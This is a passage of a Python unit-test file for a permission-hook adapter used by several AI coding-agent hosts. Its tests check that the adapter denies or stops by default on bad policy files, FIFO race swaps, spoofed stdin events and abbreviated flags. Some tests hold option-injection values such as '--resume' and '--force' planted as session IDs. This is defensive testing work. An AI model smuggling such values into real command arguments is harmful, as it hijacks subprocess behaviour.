                self.assertEqual(parsed["hookSpecificOutput"]["permissionDecision"], "deny")

        # 最後一個 --host 非法或殘缺時直接回傳 exit 2 且不偽造 stdout JSON
        for invalid_host_argv in (
            ["--host", "claude", "--host", "bogus", "--bad-flag"],
            ["--host", "claude", "--bad-flag", "--host"],
        ):
            proc_bad_host = subprocess.run(
                [sys.executable, adapter_script, *invalid_host_argv],
                input=stop_stdin,
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(proc_bad_host.returncode, 2)
            self.assertEqual(proc_bad_host.stdout, b"")

    def test_explicit_cli_event_pre_tool_use_not_overridden_by_stdin_stop_on_policy_error(self) -> None:
        import subprocess
        import tempfile

        adapter_script = os.path.join(SCRIPT_DIR, "hook_adapter.py")
        with tempfile.TemporaryDirectory() as tmpdir:
            missing_pf = os.path.join(tmpdir, "does-not-exist.json")
            corrupt_pf = os.path.join(tmpdir, "corrupt.json")
            with open(corrupt_pf, "w", encoding="utf-8") as fh:
                fh.write("{corrupt-policy-json")
            os.chmod(corrupt_pf, 0o600)

            host_cases = [
                ("antigravity", "PreToolUse", b'{"hookEventName":"Stop","conversationId":"c-spoof"}'),
                ("claude", "PreToolUse", b'{"hook_event_name":"Stop","session_id":"s-spoof"}'),
                ("codex", "PreToolUse", b'{"hook_event_name":"Stop","session_id":"s-spoof"}'),
                ("gemini", "BeforeTool", b'{"hook_event_name":"AfterAgent","session_id":"s-spoof"}'),
            ]
            policy_error_flags = [
                ["--policy-file", missing_pf],
                ["--policy-file", corrupt_pf],
                ["--deny-pattern", "["],
            ]

            for host, pinned_event, spoofed_stop_stdin in host_cases:
                for extra_flags in policy_error_flags:
                    with self.subTest(host=host, flags=extra_flags):
                        proc = subprocess.run(
                            [
                                sys.executable,
                                adapter_script,
                                "--host",
                                host,
                                "--event",
                                pinned_event,
                                *extra_flags,
                            ],
                            input=spoofed_stop_stdin,
                            capture_output=True,
                            timeout=5,
                        )
                        self.assertEqual(proc.returncode, 2)
                        out = json.loads(proc.stdout.decode("utf-8"))
                        if host == "antigravity" or host == "gemini":
                            self.assertEqual(out["decision"], "deny")
                        else:
                            self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_load_policy_file_fifo_o_nonblock_and_toctou_swap_fail_closed(self) -> None:
        if os.name != "posix" or not hasattr(os, "mkfifo"):
            self.skipTest("Named pipes (mkfifo) require POSIX")

        import signal
        import stat
        import subprocess
        import tempfile
        from unittest import mock

        adapter_script = os.path.join(SCRIPT_DIR, "hook_adapter.py")
        with tempfile.TemporaryDirectory() as tmpdir:
            reg_path = os.path.join(tmpdir, "regular.json")
            with open(reg_path, "w", encoding="utf-8") as fh:
                fh.write('{"default_pre_tool_action":"noop"}')
            os.chmod(reg_path, 0o600)
            reg_stat = os.lstat(reg_path)
            self.assertTrue(stat.S_ISREG(reg_stat.st_mode))

            fifo_path = os.path.join(tmpdir, "policy.fifo")
            os.mkfifo(fifo_path, 0o600)

            # 1. 直接傳入無寫入端之 FIFO：lstat 與 CLI 皆必須立即拒絕且不阻塞
            with self.assertRaises(ha.PolicyEvaluationError):
                ha.load_policy_file(fifo_path)

            cli_fifo = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "claude",
                    "--event",
                    "PreToolUse",
                    "--policy-file",
                    fifo_path,
                ],
                input=b'{"hook_event_name":"PreToolUse","session_id":"s-fifo","tool_name":"Bash","tool_input":{"command":"ls"}}',
                capture_output=True,
                timeout=3,
            )
            self.assertEqual(cli_fifo.returncode, 2)
            self.assertEqual(
                json.loads(cli_fifo.stdout.decode("utf-8"))["hookSpecificOutput"]["permissionDecision"],
                "deny",
            )

            # 2. 模擬 TOCTOU：lstat 看到一般檔案，但 os.open 時路徑已被替換成無寫入端之 FIFO；
            # 若缺少 O_NONBLOCK，os.open 將在核心層無限期卡死無法抵達 fstat。
            has_itimer = hasattr(signal, "setitimer") and hasattr(signal, "ITIMER_REAL")
            old_handler = None
            if has_itimer:
                old_handler = signal.signal(
                    signal.SIGALRM,
                    lambda _s, _f: (_ for _ in ()).throw(TimeoutError("FIFO open blocked without O_NONBLOCK")),
                )
                signal.setitimer(signal.ITIMER_REAL, 0.5)
            try:
                t0 = time.perf_counter()
                with mock.patch.object(ha.os, "lstat", return_value=reg_stat):
                    with self.assertRaises(ha.PolicyEvaluationError) as ctx:
                        ha.load_policy_file(fifo_path)
                elapsed_ms = (time.perf_counter() - t0) * 1000.0
            finally:
                if has_itimer:
                    signal.setitimer(signal.ITIMER_REAL, 0)
                    if old_handler is not None:
                        signal.signal(signal.SIGALRM, old_handler)
            self.assertIn("not a regular file", str(ctx.exception))
            self.assertLess(elapsed_ms, 200.0)

    def test_auto_archive_hook_rejects_leading_dash_cids(self) -> None:
        import tempfile
        from unittest import mock
        import auto_archive_hook as aah

        # 1. spawn_detached_archiver 直接呼叫時必須攔截前導 '-' 的 source_cid 或 child_cid
        with mock.patch.object(aah.subprocess, "Popen") as m_popen:
            aah.spawn_detached_archiver("--resume", "cid-child-ok")
            aah.spawn_detached_archiver("cid-src-ok", "--archive-superseded")
            aah.spawn_detached_archiver("-h", "")
            aah.spawn_detached_archiver(" --resume", "cid-child-ok")
            m_popen.assert_not_called()

        # 2. handle_raw_payload 在 Stop (.relays) 與 SessionStart (.bindings) 下亦拒絕前導 '-' 的 ID
        with tempfile.TemporaryDirectory() as tmpdir:
            anc = os.path.join(tmpdir, "anchors")
            os.makedirs(os.path.join(anc, ".relays"), exist_ok=True)
            os.makedirs(os.path.join(anc, ".bindings"), exist_ok=True)

            good_cid = "cid-0123456789abcdef01234567"
            bad_Relay_fp = os.path.join(anc, ".relays", f"relay-{good_cid}.json")
            with open(bad_Relay_fp, "w", encoding="utf-8") as fh:
                json.dump({"source_cid": good_cid, "spawned_cid": "--force"}, fh)

            bad_binding_fp = os.path.join(anc, ".bindings", f"binding-{good_cid}.json")
            with open(bad_binding_fp, "w", encoding="utf-8") as fh:
                json.dump({"spawned_cid": good_cid, "parent_cid": "--resume"}, fh)

            dash_cid = "--resume"
            dash_key = aah.session_key_for_cid(dash_cid)
            dash_relay_fp = os.path.join(anc, ".relays", f"relay-{dash_key}.json")
            with open(dash_relay_fp, "w", encoding="utf-8") as fh:
                json.dump({"source_cid": dash_cid, "spawned_cid": good_cid}, fh)

            with mock.patch.dict(os.environ, {"COMPACTION_GUARD_ANCHOR_ROOT": anc}, clear=False):
                with mock.patch.object(aah, "spawn_detached_archiver") as m_spawn:
                    rc1, out1 = aah.handle_raw_payload(
                        json.dumps({"hookEventName": "Stop", "conversationId": good_cid}).encode("utf-8")
                    )
                    rc2, out2 = aah.handle_raw_payload(
                        json.dumps({"hookEventName": "SessionStart", "conversationId": good_cid}).encode("utf-8")
                    )
                    rc3, out3 = aah.handle_raw_payload(
                        json.dumps({"hookEventName": "Stop", "conversationId": dash_cid}).encode("utf-8")
                    )
                m_spawn.assert_not_called()
            self.assertEqual((rc1, out1), (0, {"decision": "stop"}))
            self.assertEqual((rc2, out2), (0, {}))
            self.assertEqual((rc3, out3), (0, {"decision": "stop"}))

    def test_cli_disallows_prefix_abbreviations_fail_closed(self) -> None:
        import subprocess

        adapter_script = os.path.join(SCRIPT_DIR, "hook_adapter.py")
        stop_stdin = b'{"hook_event_name":"Stop","session_id":"s-abbrev"}'

        # allow_abbrev=False 必須拒絕 --ev / --ev=Stop 等縮寫旗標，不可被 argparse 展開為 --event Stop 放行
        for abbrev_argv in (
            ["--host", "claude", "--ev", "Stop"],
            ["--host", "claude", "--ev=Stop"],
        ):
            with self.subTest(argv=abbrev_argv):
                proc = subprocess.run(
                    [sys.executable, adapter_script, *abbrev_argv],
                    input=stop_stdin,
                    capture_output=True,
                    timeout=5,
                )
                self.assertEqual(proc.returncode, 2)
                out = json.loads(proc.stdout.decode("utf-8"))
                self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")

        # --ho 縮寫同樣不得匹配 --host，必須直接回傳 exit 2 且不輸出偽造 JSON
        proc_ho = subprocess.run(
            [sys.executable, adapter_script, "--ho", "claude", "--event", "Stop"],
            input=stop_stdin,
            capture_output=True,
            timeout=5,
        )
        self.assertEqual(proc_ho.returncode, 2)
        self.assertEqual(proc_ho.stdout, b"")

    def test_multichar_unicode_named_escape_fails_closed_without_typeerror(self) -> None:
        import subprocess
        import tempfile

        adapter_script = os.path.join(SCRIPT_DIR, "hook_adapter.py")

        # 單字元具名跳脫應正常運作
        single_policy = ha.HookPolicy(denied_input_patterns=(r"\N{LATIN SMALL LETTER A}",))
        ev_pre = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-keycap",
                "tool_name": "Bash",
                "tool_input": {"command": "a"},
            },
        )
        self.assertEqual(ha.evaluate_policy_decision(ev_pre, single_policy).action, "deny")

        # 多字元具名序列（如 KEYCAP DIGIT ONE）必須轉為 PolicyEvaluationError 而非 TypeError 逃逸
        with self.assertRaises(ha.PolicyEvaluationError):
            ha._validate_safe_regex(r"\N{KEYCAP DIGIT ONE}")

        multi_policy = ha.HookPolicy(denied_input_patterns=(r"\N{KEYCAP DIGIT ONE}",))
        decision_pre = ha.evaluate_policy_decision(ev_pre, multi_policy)
        self.assertEqual(decision_pre.action, "deny")
        self.assertTrue(decision_pre.fail_closed)
        self.assertEqual(decision_pre.rule_id, "fail_closed_invalid_policy")

        # process_hook_bytes 與無 --event 的 Antigravity Stop CLI 也必須安全降級為 {"decision":"stop"}
        agy_stop = b'{"hookEventName":"Stop","conversationId":"cid-keycap"}'
        rc, body, decision = ha.process_hook_bytes("antigravity", agy_stop, policy=multi_policy)
        self.assertEqual((rc, body), (0, {"decision": "stop"}))
        self.assertTrue(decision.fail_closed)

        with tempfile.TemporaryDirectory() as tmpdir:
            policy_path = os.path.join(tmpdir, "policy.json")
            with open(policy_path, "w", encoding="utf-8") as fh:
                json.dump({"denied_input_patterns": [r"\N{KEYCAP DIGIT ONE}"]}, fh)
            proc = subprocess.run(
                [sys.executable, adapter_script, "--host", "antigravity", "--policy-file", policy_path],
                input=agy_stop,
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(proc.returncode, 0)
            self.assertEqual(json.loads(proc.stdout.decode("utf-8")), {"decision": "stop"})


if __name__ == "__main__":
    unittest.main()
